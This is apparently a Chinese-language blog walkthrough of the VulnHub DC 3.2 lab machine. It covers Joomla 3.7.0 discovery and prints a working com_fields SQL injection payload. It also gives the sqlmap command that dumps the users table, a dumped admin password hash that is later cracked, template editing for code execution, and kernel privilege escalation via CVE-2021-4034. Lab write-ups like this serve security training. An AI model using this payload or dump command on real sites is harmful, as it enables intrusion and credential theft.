---
title: "VulnHub · DC 3.2"
published: 2024-10-11T13:52:00.000+00:00
description: "开机遇到报错，修改以下配置： 使用joomale cms，通过joomla扫描发现版本和组件，可能存在已知漏洞： joomscan.pl扫描结果，版本号为3.7.0 JoomlaScan扫描结果，以下为相关组件： POC如下： /index"
category: "VulnHub"
tags: ["Linux"]
draft: false
lang: zh_CN
---
开机遇到报错，修改以下配置：

![](./img-01.webp)

## 端口扫描

![](./img-02.webp)

![](./img-03.webp)

## 渗透

![](./img-04.webp)

使用joomale cms，通过joomla扫描发现版本和组件，可能存在已知漏洞：

joomscan.pl扫描结果，版本号为3.7.0

![](./img-05.webp)

JoomlaScan扫描结果，以下为相关组件：

![](./img-06.webp)

POC如下：

/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml(1,concat(0x3e,user()),0)

![](./img-07.webp)

sqlmap查账号密码，过程非常复杂，贴上最后的命令：

```
sqlmap -u "http://192.168.1.134/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=xxx" -D joomladb -T '#__users' -C name,email,id,params,password,username --dump
```

![](./img-08.webp)

admin  | freddy@norealaddress.net | 629 | {"admin_style":"","admin_language":"","language":"","editor":"","helpsite":"","timezone":""} | $2y$10$DpfpYjADpejngxNh9GnmCeyIHCWpL97CVRnGeZsVJwR0kWFlfB1Zu | admin

查询cmd5网站：

付费记录：

![](./img-09.webp)

john默认字典就跑出来了，就这还想要我的钱？

![](./img-10.webp)

修改模板：

![](./img-11.webp)

但是这里不知道为啥，访问error.php访问不到，我直接改了index.php，然后访问主页就可以了，实战建议自己添加一个php文件：

![](./img-12.webp)

## 提权：

有GCC，可以考虑内核提权：

小插曲，内核提权有风险，机器打崩了

这脏牛就没成功过，离谱：

![](./img-13.webp)

2021-4034是真的好用：

![](./img-14.webp)

![](./img-15.webp)